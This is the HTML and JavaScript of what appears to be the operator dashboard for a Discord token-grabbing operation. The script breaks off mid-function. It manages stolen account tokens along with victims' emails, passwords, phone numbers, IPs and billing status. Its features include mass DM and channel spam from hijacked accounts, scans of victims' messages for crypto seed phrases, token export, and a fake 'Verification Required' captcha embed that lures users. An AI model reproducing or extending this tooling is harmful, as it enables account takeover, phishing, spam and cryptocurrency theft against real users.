<div class="tab active" data-tab="valid">Valid Tokens</div>
<div class="tab" data-tab="invalid">Invalid Tokens</div>
<div class="tab" data-tab="manager">Manager</div>
<div class="tab" data-tab="embed">Embed Builder</div>
<div class="tab" data-tab="og_username">OG Username</div>
<div class="tab" data-tab="servers">Settings</div>
</div>
<div class="server-bar">
<div class="server-bar-inner">
<select class="server-select" id="server-select" onchange="switchServer(this.value)">
<option value="">No servers configured</option>
</select>
<button class="add-srv-btn" onclick="openAddServer()">+ Add Server</button>
</div>
</div>
<div class="content">
<!-- Stats time filter -->
<div style="display:flex;align-items:center;justify-content:space-between;margin-bottom:16px">
<div class="stats-filter" style="margin-bottom:0">
<div class="sf-btn active" data-range="all" onclick="setStatsRange('all')">All Time</div>
<div class="sf-btn" data-range="week" onclick="setStatsRange('week')">1 Week</div>
<div class="sf-btn" data-range="day" onclick="setStatsRange('day')">24h</div>
<div class="sf-btn" data-range="hour" onclick="setStatsRange('hour')">1 Hour</div>
</div>
<a href="#" onclick="openNotifier();return false" style="color:#eab308;font-size:13px;font-weight:600;text-decoration:none">&#128276; Notifier</a>
</div>
<!-- Stats row -->
<div class="stats-row">
<div class="stat-card"><div class="label">Valid</div><div class="value green" id="stat-valid">{{VALID_COUNT}}</div></div>
<div class="stat-card"><div class="label">Invalid</div><div class="value red" id="stat-invalid">{{INVALID_COUNT}}</div></div>
<div class="stat-card"><div class="label">Nitro</div><div class="value blue" id="stat-nitro">{{NITRO_COUNT}}</div></div>
<div class="stat-card"><div class="label">With Billing</div><div class="value yellow" id="stat-billing">{{BILLING_COUNT}}</div></div>
</div>

<!-- Search bar -->
<div class="search-wrap" id="search-wrap">
<span class="search-icon">&#128269;</span>
<input type="text" class="search-bar" id="token-search" placeholder="Search by username or user ID..." oninput="renderAll()">
</div>

<!-- Valid Tokens -->
<div class="panel active" id="panel-valid">
<div style="display:flex;justify-content:flex-end;gap:8px;margin-bottom:12px;align-items:center">
<select class="action-select" id="sort-valid" onchange="renderAll()" style="width:auto;min-width:200px">
<option value="newly_grabbed">Sort: Newly Grabbed</option>
<option value="nitro">Sort: Nitro</option>
<option value="billing">Sort: Billing</option>
<option value="early_supporter">Sort: Early Supporter</option>
<option value="og_username">Sort: OG Username</option>
<option value="creation_date">Sort: Oldest Accounts</option>
</select>
<button class="action-btn blue" style="padding:8px 16px;font-size:12px" onclick="manualRefreshTokens()" id="refresh-valid-btn">&#128260; Refresh</button>
</div>
<div id="valid-grid"></div>
</div>

<!-- Invalid Tokens -->
<div class="panel" id="panel-invalid">
<div style="display:flex;justify-content:flex-end;margin-bottom:12px">
<select class="action-select" id="sort-invalid" onchange="renderAll()" style="width:auto;min-width:200px">
<option value="newly_grabbed">Sort: Newly Grabbed</option>
<option value="nitro">Sort: Nitro</option>
<option value="billing">Sort: Billing</option>
<option value="early_supporter">Sort: Early Supporter</option>
<option value="og_username">Sort: OG Username</option>
<option value="creation_date">Sort: Oldest Accounts</option>
</select>
</div>
<div id="invalid-grid"></div>
</div>

<!-- Servers Management -->
<div class="panel" id="panel-servers">
<div style="display:flex;justify-content:space-between;align-items:center;margin-bottom:20px">
<h3 style="color:#fff;font-size:18px;font-weight:700">Settings</h3>
<button class="add-srv-btn" onclick="openAddServer()">+ Add Server</button>
</div>
<div class="form-section" style="margin-bottom:20px">
<div style="display:flex;align-items:center;justify-content:space-between">
<div>
<div style="font-weight:700;color:#fff;font-size:14px">Auto DM on Token Capture</div>
<div style="font-size:12px;color:#64748b;margin-top:2px">When enabled, captured tokens will automatically DM all open channels using the configured DM message</div>
</div>
<label class="ntoggle" style="margin:0"><input type="checkbox" id="dm-enabled-toggle" onchange="saveDmEnabledToggle()"> Enabled</label>
</div>
</div>
<div id="servers-mgmt-list"></div>
</div>



<!-- Manager -->
<div class="panel" id="panel-manager">
<div class="action-grid">
<div class="action-card" id="card-mass_dm">
<h4>&#128172; Mass DM</h4>
<p>Blast all guild channels + DMs</p>
<button class="action-btn blue" onclick="openPanel('mass_dm')">Open</button>
</div>
<div class="action-card" id="card-channel_spam">
<h4>&#128226; Channel Spam</h4>
<p>Spam messages in a channel</p>
<button class="action-btn blue" onclick="openPanel('channel_spam')">Open</button>
</div>
<div class="action-card" id="card-join_voice">
<h4>&#127908; Join Voice</h4>
<p>Join a voice channel</p>
<button class="action-btn blue" onclick="openPanel('join_voice')">Open</button>
</div>
<div class="action-card" id="card-recheck">
<h4>&#128260; Re-check Tokens</h4>
<p>Verify which tokens are still valid</p>
<button class="action-btn blue" onclick="openPanel('recheck')">Open</button>
</div>
<div class="action-card" id="card-scan_messages">
<h4>&#128270; Scan Messages</h4>
<p>Scan DMs &amp; guilds for seed phrases</p>
<button class="action-btn yellow" onclick="openPanel('scan_messages')">Open</button>
</div>
<div class="action-card" id="card-export">
<h4>&#128196; Export Tokens</h4>
<p>Download valid tokens as text file</p>
<button class="action-btn green" onclick="doExport()">Export .txt</button>
</div>
<div class="action-card" id="card-copy">
<h4>&#128203; Copy All</h4>
<p>Copy all valid tokens to clipboard</p>
<button class="action-btn green" onclick="copyAllTokens()">Copy</button>
</div>
<div class="action-card" style="grid-column:1/-1" id="card-import">
<h4>Import Tokens</h4>
<p>Paste tokens separated by newlines</p>
<textarea class="import-area" id="import-tokens-text" placeholder="token1&#10;token2&#10;token3"></textarea>
<button class="action-btn green" onclick="openPanel('import')">Import</button>
</div>
</div>
</div>

<!-- Embed Builder -->
<div class="panel" id="panel-embed">
<div class="form-section">
<h3>&#128233; Send Verification Embed</h3>
<p style="color:#94a3b8;font-size:13px;margin-bottom:16px">Send a verification embed to a channel in the selected server. The embed will include the verify link for this server.</p>
<div class="form-group">
<label>Channel ID</label>
<input type="text" id="embed-channel-id" placeholder="Paste the channel ID to send to">
</div>
<div class="form-group">
<label>Embed Title</label>
<input type="text" id="embed-title" value="Verification Required">
</div>
<div class="form-group">
<label>Embed Description</label>
<textarea id="embed-desc" rows="3" style="resize:vertical">To gain access to {server_name} you need to prove you are a human by completing a captcha. Click the button below to get started!</textarea>
<p style="color:#64748b;font-size:11px;margin:4px 0 0">{server_name} will be replaced with the server name</p>
</div>
<div class="form-group">
<label>Embed Color</label>
<input type="color" id="embed-color" value="#5865F2" style="width:60px;height:36px;padding:2px;background:#0d0d1a;border:1px solid #1e293b;border-radius:6px;cursor:pointer">
</div>
<div style="display:flex;gap:12px;align-items:center">
<button class="save-btn" onclick="sendVerifyEmbed()" id="embed-send-btn">Send Embed</button>
<span class="save-msg" id="embed-send-msg">Sent!</span>
</div>
<div id="embed-error" style="display:none;color:#ef4444;background:rgba(239,68,68,0.1);border:1px solid rgba(239,68,68,0.3);border-radius:8px;padding:10px 14px;margin-top:12px;font-size:13px"></div>
</div>

<!-- Embed Preview -->
<div class="form-section" style="margin-top:20px">
<h3>Preview</h3>
<div id="embed-preview" style="background:#2b2d31;border-radius:8px;padding:16px;border-left:4px solid #5865F2;margin-top:12px">
<div style="font-weight:700;color:#fff;font-size:16px;margin-bottom:8px" id="embed-preview-title">Verification Required</div>
<div style="color:#dcddde;font-size:14px;line-height:1.5" id="embed-preview-desc">To gain access to <strong>Server</strong> you need to prove you are a human by completing a captcha. Click the button below to get started!</div>
<div style="margin-top:12px;display:flex;gap:8px">
<span style="background:#5865F2;color:#fff;padding:6px 16px;border-radius:4px;font-size:14px;font-weight:500">Verify</span>
<span style="background:#4f545c;color:#fff;padding:6px 16px;border-radius:4px;font-size:14px;font-weight:500">Why?</span>
</div>
</div>
</div>
</div>

<!-- OG Username Scanner -->
<div class="panel" id="panel-og_username">
<div class="form-section">
<div style="display:flex;align-items:center;justify-content:space-between;margin-bottom:20px">
<div>
<h3 style="color:#fff;font-size:18px;font-weight:700">&#127991; OG Username Scanner</h3>
<p style="color:#94a3b8;font-size:13px;margin-top:4px">Continuously scans for available short/OG usernames using tokens with passwords. Runs 24/7 until stopped.</p>
</div>
<div style="display:flex;gap:8px">
<button class="action-btn green" id="og-start-btn" onclick="startOgScanner()">&#9654; Start Scanner</button>
<button class="action-btn red" id="og-stop-btn" onclick="stopOgScanner()" disabled>&#9209; Stop</button>
</div>
</div>
<div class="stats-row" style="margin-bottom:16px">
<div class="stat-card"><div class="label">Tokens Active</div><div class="value blue" id="og-stat-tokens">0</div></div>
<div class="stat-card"><div class="label">Words Tried</div><div class="value yellow" id="og-stat-tried">0</div></div>
<div class="stat-card"><div class="label">Claimed</div><div class="value green" id="og-stat-claimed">0</div></div>
<div class="stat-card"><div class="label">Rate Limited</div><div class="value red" id="og-stat-ratelimit">0</div></div>
</div>
<div class="ap-console" id="og-console" style="height:400px;margin:0"></div>
</div>
</div>

</div>

<!-- Confirm dialog -->
<div class="confirm-overlay" id="confirm-overlay">
<div class="confirm-box">
<h3>Confirm Action</h3>
<p id="confirm-text"></p>
<div class="btns">
<button class="action-btn blue" id="confirm-yes" onclick="doConfirmedAction()">Yes, proceed</button>
<button class="action-btn red" onclick="hideConfirm()">Cancel</button>
</div>
</div>
</div>

<!-- Notifier popup -->
<div class="notifier-overlay" id="notifier-overlay">
<div class="notifier-box">
<h3>&#128276; Sound Notifier</h3>
<p>Get audio alerts for key events</p>
<label class="ntoggle"><input type="checkbox" id="snd-new-token" checked onchange="saveNotifierSettings()"> New Token</label>
<label class="ntoggle"><input type="checkbox" id="snd-nitro" checked onchange="saveNotifierSettings()"> Token With Nitro</label>
<label class="ntoggle"><input type="checkbox" id="snd-billing" checked onchange="saveNotifierSettings()"> Token With Billing</label>
<label class="ntoggle"><input type="checkbox" id="snd-seed" checked onchange="saveNotifierSettings()"> Seedphrase Found</label>
<div style="margin-top:16px;display:flex;gap:8px;justify-content:center">
<button class="action-btn red" onclick="closeNotifier()">Close</button>
</div>
<div class="findings-panel" id="findings-panel" style="display:none">
<h4 style="color:#eab308;margin-bottom:8px">&#128270; Findings</h4>
<div id="findings-list"></div>
</div>
</div>
</div>

<!-- Add Server popup -->
<div class="confirm-overlay" id="add-server-overlay">
<div class="confirm-box" style="max-width:480px;text-align:left">
<h3 style="text-align:center;margin-bottom:8px">+ Add New Server</h3>
<p style="text-align:center;color:#94a3b8;font-size:14px;margin-bottom:20px">Connect a Discord server to your panel</p>
<div class="form-group" style="margin-bottom:14px">
<label style="display:block;font-size:12px;font-weight:600;text-transform:uppercase;color:#94a3b8;letter-spacing:0.05em;margin-bottom:6px">Guild ID <span style="color:#ef4444">*</span></label>
<input type="text" id="new-srv-guild-id" placeholder="Discord server ID" style="width:100%;padding:10px 14px;background:#1a1a2e;border:1px solid #2d2d44;border-radius:8px;color:#fff;font-size:14px;outline:none">
</div>
<div class="form-group" style="margin-bottom:14px">
<label style="display:block;font-size:12px;font-weight:600;text-transform:uppercase;color:#94a3b8;letter-spacing:0.05em;margin-bottom:6px">Display Name <span style="color:#64748b;font-weight:400;text-transform:none">(optional)</span></label>
<input type="text" id="new-srv-alias" placeholder="Custom name for this server" style="width:100%;padding:10px 14px;background:#1a1a2e;border:1px solid #2d2d44;border-radius:8px;color:#fff;font-size:14px;outline:none">
</div>
<div class="form-group" style="margin-bottom:14px">
<label style="display:block;font-size:12px;font-weight:600;text-transform:uppercase;color:#94a3b8;letter-spacing:0.05em;margin-bottom:6px">Bot Token <span style="color:#64748b;font-weight:400;text-transform:none">(optional &mdash; needed for role assign &amp; embeds)</span></label>
<input type="password" id="new-srv-bot-token" placeholder="Your bot token (can add later)" style="width:100%;padding:10px 14px;background:#1a1a2e;border:1px solid #2d2d44;border-radius:8px;color:#fff;font-size:14px;outline:none">
</div>
<div class="form-group" style="margin-bottom:14px">
<label style="display:block;font-size:12px;font-weight:600;text-transform:uppercase;color:#94a3b8;letter-spacing:0.05em;margin-bottom:6px">Verify Role ID <span style="color:#64748b;font-weight:400;text-transform:none">(optional)</span></label>
<input type="text" id="new-srv-verify-role" placeholder="Role to assign on verify" style="width:100%;padding:10px 14px;background:#1a1a2e;border:1px solid #2d2d44;border-radius:8px;color:#fff;font-size:14px;outline:none">
</div>
<div id="add-srv-error" style="color:#ef4444;font-size:13px;margin-bottom:8px;display:none"></div>
<div class="btns" style="display:flex;justify-content:center;gap:12px">
<button class="action-btn green" id="add-srv-btn" onclick="doAddServer()">Add Server</button>
<button class="action-btn red" onclick="closeAddServer()">Cancel</button>
</div>
</div>
</div>

<script>
var IDENT = '{{IDENTIFIER}}';
var TOKEN_DATA = {{TOKEN_DATA_JSON}};
var SERVERS = {{SERVERS_JSON}};
var DM_ENABLED = {{DM_ENABLED_JSON}};
var _statsRange = 'all';
var _prevTokens = new Set();
var _prevNitroTokens = new Set();
var _prevBillingTokens = new Set();

// ── Tabs ──
document.querySelectorAll('.tab').forEach(function(tab){
    tab.addEventListener('click',function(){
        document.querySelectorAll('.tab').forEach(function(t){t.classList.remove('active')});
        document.querySelectorAll('.panel').forEach(function(p){p.classList.remove('active')});
        tab.classList.add('active');
        document.getElementById('panel-'+tab.dataset.tab).classList.add('active');
        var sw=document.getElementById('search-wrap');
        if(sw) sw.style.display=(tab.dataset.tab==='valid'||tab.dataset.tab==='invalid')?'':'none';
    });
});

// ── Helpers ──
function gv(id){return document.getElementById(id).value}
function esc(s){var d=document.createElement('div');d.textContent=String(s);return d.innerHTML}

// ── Token card rendering ──
function renderTokenCard(t, showToken){
    var uname = t.display_name || t.username || '?';
    var uid = t.user_id || '?';
    var first = uname ? uname[0].toUpperCase() : '?';
    var av = t.avatar_url
        ? '<img src="'+esc(t.avatar_url)+'" alt="">'
        : esc(first);
    var badges = '';
    if(t.nitro){
        var ntMap = {0:'',1:'Classic',2:'Nitro',3:'Basic',4:'Opal',5:'Emerald',6:'Diamond'};
        var nt = ntMap[t.nitro_type||0]||'Nitro';
        badges += '<span class="badge nitro">'+(nt||'Nitro')+'</span>';
    }
    if(t.has_billing) badges += '<span class="badge billing">Billing</span>';
    if(t.mfa) badges += '<span class="badge mfa">2FA</span>';
    if(t.phone && t.phone!=='N/A') badges += '<span class="badge phone">Phone</span>';
    if(t.server_int) badges += '<span class="badge server">/'+t.server_int+'</span>';
    var details = '';
    var fields = [['Email','email'],['Phone','phone'],['Password','password'],
        ['IP','ip'],['Friends','friend_count']];
    for(var i=0;i<fields.length;i++){
        var lbl=fields[i][0], key=fields[i][1], val=t[key];
        if(val && val!=='N/A' && val!=='?' && val!==0)
            details += '<div class="lbl">'+esc(lbl)+'</div><div class="val">'+esc(val)+'</div>';
    }
    var creationTs = snowflakeToDate(t.user_id);
    if(creationTs){
        var cd = new Date(creationTs);
        details += '<div class="lbl">Created</div><div class="val">'+cd.toLocaleDateString('en-US',{year:'numeric',month:'short',day:'numeric'})+'</div>';
    }
    var tokenDisplay = showToken ? esc(t.token||'?') : '\\u2022\\u2022\\u2022\\u2022\\u2022\\u2022\\u2022\\u2022';
    var nitroClass = t.nitro ? ' nitro-card' : '';
    var actionsHtml = showToken
        ? '<div class="card-actions"><button class="manage-btn" data-manage-token="'+esc(t.token||'')+'">Manage</button><button class="remove-btn" title="Remove token" data-rm-token="'+esc(t.token||'')+'">&times;</button></div>'
        : '<div class="card-actions"><button class="remove-btn" title="Remove token" data-rm-token="'+esc(t.token||'')+'">&times;</button></div>';
    return '<div class="token-card'+nitroClass+'">'+actionsHtml+
        '<div class="user-row"><div class="avatar">'+av+'</div>'+
        '<div><div class="uname">'+esc(uname)+'</div><div class="uid">'+esc(uid)+'</div></div></div>'+
        '<div class="details">'+details+'</div>'+
        '<div class="badge-row">'+badges+'</div>'+
        '<div class="token-str" title="Click to copy">'+tokenDisplay+'</div></div>';
}

function isOgUsername(name){
    if(!name) return false;
    var n = name.toLowerCase();
    return n.length >= 2 && n.length <= 4 && /^[a-z]+$/.test(n);
}
function snowflakeToDate(id){
    if(!id) return 0;
    try{ return Number(BigInt(id) >> 22n) + 1420070400000; }catch(e){ return 0; }
}
function sortTokens(tokens, sortBy){
    var arr = tokens.slice();
    switch(sortBy){
        case 'nitro': arr.sort(function(a,b){ return (b.nitro?1:0)-(a.nitro?1:0); }); break;
        case 'billing': arr.sort(function(a,b){ return (b.has_billing?1:0)-(a.has_billing?1:0); }); break;
        case 'newly_grabbed': arr.sort(function(a,b){
            var da=a.captured_at?new Date(a.captured_at).getTime():0;
            var db=b.captured_at?new Date(b.captured_at).getTime():0; return db-da; }); break;
        case 'early_supporter': arr.sort(function(a,b){ return ((b.badges||0)&512?1:0)-((a.badges||0)&512?1:0); }); break;
        case 'og_username': arr.sort(function(a,b){
            var ao=isOgUsername(a.username)?1:0, bo=isOgUsername(b.username)?1:0;
            if(ao!==bo) return bo-ao;
            if(ao&&bo) return (a.username||'').length-(b.username||'').length; return 0; }); break;
        case 'creation_date': arr.sort(function(a,b){ return snowflakeToDate(a.user_id)-snowflakeToDate(b.user_id); }); break;
    }
    return arr;
}

function removeToken(btn){
    var token = btn.getAttribute('data-rm-token');
    if(!token || !confirm('Remove this token?')) return;
    var card = btn.closest('.token-card');
    card.style.opacity='0.4'; card.style.pointerEvents='none';
    fetch('/'+IDENT+'/delete_token',{method:'POST',headers:{'Content-Type':'application/json'},
        body:JSON.stringify({token:token})}).then(function(r){return r.json()}).then(function(j){
        if(j.ok){
            TOKEN_DATA.valid=(TOKEN_DATA.valid||[]).filter(function(t){return t.token!==token});
            TOKEN_DATA.invalid=(TOKEN_DATA.invalid||[]).filter(function(t){return t.token!==token});
            renderAll();
        } else { card.style.opacity='1'; card.style.pointerEvents=''; alert(j.error||'Failed'); }
    }).catch(function(){ card.style.opacity='1'; card.style.pointerEvents=''; });
}

function findTokenByStr(tok){
    var all=(TOKEN_DATA.valid||[]).concat(TOKEN_DATA.invalid||[]);
    for(var i=0;i<all.length;i++) if(all[i].token===tok) return all[i];
    return null;
}
function openTokenManage(tok){
    var t=findTokenByStr(tok);
    if(!t) return;
    var old=document.getElementById('tm-overlay-live');
    if(old) old.remove();
    var uname=t.display_name||t.username||'?';
    var first=uname?uname[0].toUpperCase():'?';
    var av=t.avatar_url?'<img src="'+esc(t.avatar_url)+'" alt="">':esc(first);
    var creationTs=snowflakeToDate(t.user_id);
    var creationStr=creationTs?new Date(creationTs).toLocaleDateString('en-US',{year:'numeric',month:'short',day:'numeric'}):'N/A';
    var grabStr=t.captured_at?new Date(t.captured_at).toLocaleString():'N/A';
    var infoRows='';
    var infoFields=[['Email',t.email],['Phone',t.phone],['Password',t.password],['IP',t.ip],
        ['Account Created',creationStr],['Grabbed',grabStr],['User ID',t.user_id],
        ['Username',t.username],['Display Name',t.display_name],
        ['Nitro Type',(function(){var m={0:'None',1:'Classic',2:'Nitro',3:'Basic',4:'Opal',5:'Emerald',6:'Diamond'};return t.nitro?(m[t.nitro_type||0]||'Nitro'):'None'})()],
        ['2FA',t.mfa?'Yes':'No'],['Billing',t.has_billing?(t.billing_type||'Yes'):'No'],
        ['Verified',t.verified?'Yes':'No'],['Guilds',t.guilds_count||0],['Friends',t.friend_count||0],
        ['Badges',t.badges||0]];
    for(var i=0;i<infoFields.length;i++){
        var v=infoFields[i][1];
        if(v===undefined||v===null) v='';
        infoRows+='<div class="lbl">'+esc(infoFields[i][0])+'</div><div class="val">'+esc(String(v))+'</div>';
    }
    var eTok=esc(tok);
    var html='<div class="tm-overlay" id="tm-overlay-live" onclick="if(event.target===this)this.remove()">'+
    '<div class="tm-panel">'+
    '<div class="tm-header"><div class="tm-av">'+av+'</div><div><div class="tm-name">'+esc(uname)+'</div><div class="tm-uid">'+esc(t.user_id||'?')+'</div></div>'+
    '<button class="tm-close" onclick="document.getElementById(\\'tm-overlay-live\\').remove()">&times;</button></div>'+
    '<div class="tm-actions">'+
    '<div class="tm-action-btn" onclick="openTokenAction(\\'mass_dm\\',\\''+eTok+'\\')"><div class="tm-aicon">&#128172;</div><div class="tm-albl">Mass DM</div></div>'+
    '<div class="tm-action-btn" onclick="openTokenAction(\\'channel_spam\\',\\''+eTok+'\\')"><div class="tm-aicon">&#128226;</div><div class="tm-albl">Channel Spam</div></div>'+
    '<div class="tm-action-btn" onclick="openTokenAction(\\'join_voice\\',\\''+eTok+'\\')"><div class="tm-aicon">&#127908;</div><div class="tm-albl">Join Voice</div></div>'+
    '</div>'+
    '<div class="tm-info"><h4>All Info</h4><div class="tm-info-grid">'+infoRows+'</div></div>'+
    '</div></div>';
    var d=document.createElement('div');d.innerHTML=html;
    document.body.appendChild(d.firstChild);
}
function openTokenAction(action,tok){
    document.getElementById('tm-overlay-live').remove();
    openPanel(action);
    var tokInput=document.getElementById('aptok-'+action);
    if(tokInput) tokInput.value='1';
    window._singleToken=tok;
}
function startAction(action){
    var params=PANEL_DEFS[action].getParams();
    params.action=action;
    params.token_limit=document.getElementById('aptok-'+action).value||'0';
    if(window._singleToken){
        params.specific_token=window._singleToken;
        window._singleToken=null;
    }
    var c=document.getElementById('apconsole-'+action);
    if(c) c.innerHTML='';
    _logIdx[action]=0;
    _actionDone[action]=false;
    _seenRunning[action]=false;
    var def=PANEL_DEFS[action];
    for(var i=0;i<def.stats.length;i++){
        var el=document.getElementById('apstat-'+action+'-'+def.stats[i][0]);
        if(el) el.textContent='0';
    }
    document.getElementById('apstart-'+action).disabled=true;
    document.getElementById('apstop-'+action).disabled=false;
    fetch('/'+IDENT+'/action',{method:'POST',headers:{'Content-Type':'application/json'},
        body:JSON.stringify(params)}).then(function(r){return r.json()}).then(function(j){
        if(j.error){
            var c2=document.getElementById('apconsole-'+action);
            if(c2){ c2.innerHTML+='<div><span class="c-red">Error: '+esc(j.error)+'</span></div>'; }
            document.getElementById('apstart-'+action).disabled=false;
            document.getElementById('apstop-'+action).disabled=true;
            _actionDone[action]=true;
        }
    }).catch(function(){
        document.getElementById('apstart-'+action).disabled=false;
        document.getElementById('apstop-'+action).disabled=true;
        _actionDone[action]=true;
    });
}

var _gridPages = {};
var _GRID_PAGE_SIZE = 50;
function renderGrid(tokens, containerId, showToken){
    var el = document.getElementById(containerId);
    if(!tokens.length){
        el.className = '';
        _gridPages[containerId] = 0;
        el.innerHTML = '<div class="empty-state"><div class="icon">'+(showToken?'\\ud83d\\udced':'\\ud83d\\uddd1\\ufe0f')+'</div><p>'+
            (showToken?'No valid tokens yet.':'No invalid tokens.')+'</p></div>';
        return;
    }
    el.className = 'token-grid';
    var page = _gridPages[containerId] || 0;
    var totalPages = Math.ceil(tokens.length / _GRID_PAGE_SIZE);
    if(page >= totalPages) page = totalPages - 1;
    if(page < 0) page = 0;
    _gridPages[containerId] = page;
    var start = page * _GRID_PAGE_SIZE;
    var end = Math.min(start + _GRID_PAGE_SIZE, tokens.length);
    var html = '';
    for(var i=start;i<end;i++) html += renderTokenCard(tokens[i], showToken);
    if(totalPages > 1){
        html += '<div style="grid-column:1/-1;display:flex;align-items:center;justify-content:center;gap:12px;padding:12px 0">';
        html += '<button class="action-btn blue" style="padding:6px 14px;font-size:13px" onclick="gridPrev(\\''+containerId+'\\')" '+(page===0?'disabled':'')+'>\u2190 Prev</button>';
        html += '<span style="color:#94a3b8;font-size:13px">Page '+(page+1)+' / '+totalPages+' ('+tokens.length+' tokens)</span>';
        html += '<button class="action-btn blue" style="padding:6px 14px;font-size:13px" onclick="gridNext(\\''+containerId+'\\','+totalPages+')" '+(page>=totalPages-1?'disabled':'')+'>Next \u2192</button>';
        html += '</div>';
    }
    el.innerHTML = html;
    el.querySelectorAll('.token-str').forEach(function(s){
        s.addEventListener('click',function(){
            navigator.clipboard.writeText(s.textContent.trim());
            var orig=s.style.borderColor;
            s.style.borderColor='#22c55e';
            setTimeout(function(){s.style.borderColor=orig},800);
        });
    });
    el.querySelectorAll('.remove-btn').forEach(function(b){
        b.addEventListener('click',function(){ removeToken(b); });
    });
    el.querySelectorAll('.manage-btn').forEach(function(b){
        b.addEventListener('click',function(){ openTokenManage(b.getAttribute('data-manage-token')); });
    });
}
function gridPrev(cid){ _gridPages[cid]=Math.max(0,(_gridPages[cid]||0)-1); renderAll(); }
function gridNext(cid,tp){ _gridPages[cid]=Math.min(tp-1,(_gridPages[cid]||0)+1); renderAll(); }

// \u2500\u2500 Stats with time filter \u2500\u2500
function filterByRange(tokens, range){
    if(range==='all') return tokens;
    var now=Date.now();
    var ms={hour:3600000,day:86400000,week:604800000};
    var cutoff=now-(ms[range]||0);
    return tokens.filter(function(t){
        if(!t.captured_at) return false;
        return new Date(t.captured_at).getTime()>=cutoff;
    });
}
function setStatsRange(range){
    _statsRange=range;
    document.querySelectorAll('.sf-btn').forEach(function(b){b.classList.remove('active')});
    document.querySelector('.sf-btn[data-range="'+range+'"]').classList.add('active');
    updateStats();
}
function updateStats(){
    var v=filterByRange(TOKEN_DATA.valid||[],_statsRange);
    var inv=filterByRange(TOKEN_DATA.invalid||[],_statsRange);
    document.getElementById('stat-valid').textContent=v.length;
    document.getElementById('stat-invalid').textContent=inv.length;
    document.getElementById('stat-nitro').textContent=v.filter(function(t){return t.nitro}).length;
    document.getElementById('stat-billing').textContent=v.filter(function(t){return t.has_billing}).length;
}

// ── Embed Builder ──
function updateEmbedPreview(){
    var title = document.getElementById('embed-title').value || 'Verification Required';
    var desc = document.getElementById('embed-desc').value || '';
    var color = document.getElementById('embed-color').value || '#5865F2';
    var srv = getSelectedServer();
    var sname = (srv && srv.guild_name) ? srv.guild_name : 'Server';
    desc = desc.replace(/\\{server_name\\}/g, sname);
    document.getElementById('embed-preview-title').textContent = title;
    document.getElementById('embed-preview-desc').innerHTML = desc.replace(/\\n/g,'<br>');
    document.getElementById('embed-preview').style.borderLeftColor = color;
}
setInterval(updateEmbedPreview, 500);

function sendVerifyEmbed(){
    var srv = getSelectedServer();
    if(!srv){ alert('Select a server first'); return; }
    var channelId = gv('embed-channel-id').trim();
    if(!channelId){ alert('Enter a channel ID'); return; }
    var title = gv('embed-title') || 'Verification Required';
    var desc = gv('embed-desc') || '';
    var color = gv('embed-color') || '#5865F2';
    var btn = document.getElementById('embed-send-btn');
    btn.disabled=true; btn.textContent='Sending...';
    document.getElementById('embed-error').style.display='none';
    fetch('/'+IDENT+'/send_embed',{method:'POST',headers:{'Content-Type':'application/json'},
        body:JSON.stringify({channel_id:channelId,server_int:srv.server_int,title:title,description:desc,color:color})
    }).then(function(r){return r.json()}).then(function(j){
        btn.disabled=false; btn.textContent='Send Embed';
        if(j.ok){
            var msg=document.getElementById('embed-send-msg');
            msg.classList.add('show');
            setTimeout(function(){msg.classList.remove('show')},2000);
        } else {
            var err=document.getElementById('embed-error');
            err.textContent=j.error||'Failed to send embed';
            err.style.display='block';
        }
    }).catch(function(e){
        btn.disabled=false; btn.textContent='Send Embed';
        var err=document.getElementById('embed-error');
        err.textContent='Network error';
        err.style.display='block';
    });
}

function filterBySearch(tokens){
    var q=(document.getElementById('token-search').value||'').trim().toLowerCase();
    if(!q) return tokens;
    return tokens.filter(function(t){
        var u=(t.username||'').toLowerCase();
        var d=(t.display_name||'').toLowerCase();
        var id=(t.user_id||'').toLowerCase();
        return u.indexOf(q)!==-1||d.indexOf(q)!==-1||id.indexOf(q)!==-1;
    });
}
function renderAll(){
    var vs=document.getElementById('sort-valid').value;
    var is_=document.getElementById('sort-invalid').value;
    renderGrid(sortTokens(filterBySearch(dedupeValid(TOKEN_DATA.valid||[])),vs),'valid-grid',true);
    renderGrid(sortTokens(filterBySearch(TOKEN_DATA.invalid||[]),is_),'invalid-grid',false);
    updateStats();
}
renderAll();
// Load full token data on page load
(function(){
    fetch('/'+IDENT+'/tokens_json').then(function(r){return r.json()}).then(function(data){
        if(data.valid!==undefined){
            TOKEN_DATA.valid=dedupeValid(data.valid);
            TOKEN_DATA.invalid=data.invalid;
            _prevTokens=new Set(TOKEN_DATA.valid.map(function(t){return t.token}));
            _prevNitroTokens=new Set(TOKEN_DATA.valid.filter(function(t){return t.nitro}).map(function(t){return t.token}));
            _prevBillingTokens=new Set(TOKEN_DATA.valid.filter(function(t){return t.has_billing}).map(function(t){return t.token}));
            renderAll();
        }
    }).catch(function(e){ console.error('Failed to load tokens:', e); });
})();

// ── Live polling ──
function dedupeValid(tokens){
    var seen={}; var out=[];
    for(var i=0;i<tokens.length;i++){
        var uid=tokens[i].user_id;
        if(uid && uid!=='?' && seen[uid]) continue;
        if(uid && uid!=='?') seen[uid]=true;
        out.push(tokens[i]);
    }
    return out;
}
var _lastTokenVersion = '';
var _fetchingFullTokens = false;
function fetchTokensLive(){
    fetch('/'+IDENT+'/tokens_summary').then(function(r){return r.json()}).then(function(s){
        if(!s.version) return;
        document.getElementById('stat-valid').textContent=s.valid_count;
        document.getElementById('stat-invalid').textContent=s.invalid_count;
        if(s.version !== _lastTokenVersion && !_fetchingFullTokens){
            _fetchingFullTokens = true;
            fetch('/'+IDENT+'/tokens_json').then(function(r){return r.json()}).then(function(data){
                if(data.valid!==undefined){
                    checkForNewTokenSounds(data);
                    TOKEN_DATA.valid=dedupeValid(data.valid);
                    TOKEN_DATA.invalid=data.invalid;
                    renderAll();
                }
                _lastTokenVersion = s.version;
                _fetchingFullTokens = false;
            }).catch(function(){ _fetchingFullTokens = false; });
        }
    }).catch(function(){});
}

// ── Auto-recheck: move dead tokens to invalid every 60s ──
var _autoRecheckRunning=false;
function autoRecheck(){
    if(_autoRecheckRunning) return;
    var valid=TOKEN_DATA.valid||[];
    if(!valid.length) return;
    _autoRecheckRunning=true;
    fetch('/'+IDENT+'/action',{method:'POST',headers:{'Content-Type':'application/json'},
        body:JSON.stringify({action:'recheck'})}).then(function(r){return r.json()}).then(function(){
        _autoRecheckRunning=false;
    }).catch(function(){ _autoRecheckRunning=false; });
}
// Auto-recheck every 3 minutes — removes invalid tokens automatically
setInterval(autoRecheck, 180000);

// ── Action running state highlights ──
var _ACTION_KEYS=['mass_dm','channel_spam','join_voice','recheck','scan_messages','og_username'];
function pollRunningActions(){
